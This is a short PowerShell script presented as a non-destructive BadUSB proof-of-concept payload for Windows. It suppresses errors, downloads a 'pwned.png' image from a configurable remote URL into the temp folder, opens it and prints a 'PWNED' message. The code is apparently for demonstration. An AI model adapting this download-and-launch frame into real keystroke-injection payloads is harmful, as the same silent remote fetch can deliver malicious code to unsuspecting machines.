# PWNED - BadUSB proof-of-concept payload (Windows)
# Non-destructive. Downloads a demo image and opens it. Changes nothing else.
$ErrorActionPreference = 'SilentlyContinue'

# --- CONFIG (rewritten by config.sh) ---
$Base = 'https://raw.githubusercontent.com/ewanvnk-coder/badusb-pwntest/main'
# ----------------------------------------

Write-Host ''
Write-Host '  [*] BadUSB demo payload running...' -ForegroundColor Green
Write-Host ('  [*] OS: ' + [System.Environment]::OSVersion.VersionString)
Write-Host '  [*] Downloading proof-of-concept image...' -ForegroundColor Green

$img = Join-Path $env:TEMP 'pwned.png'
try {
    Invoke-WebRequest -UseBasicParsing -Uri "$Base/pwned.png" -OutFile $img
    Start-Process $img
    Write-Host '  [+] PWNED. (nothing was changed)' -ForegroundColor Red
} catch {
    Write-Host "  [!] Download failed: $($_.Exception.Message)" -ForegroundColor Yellow
}
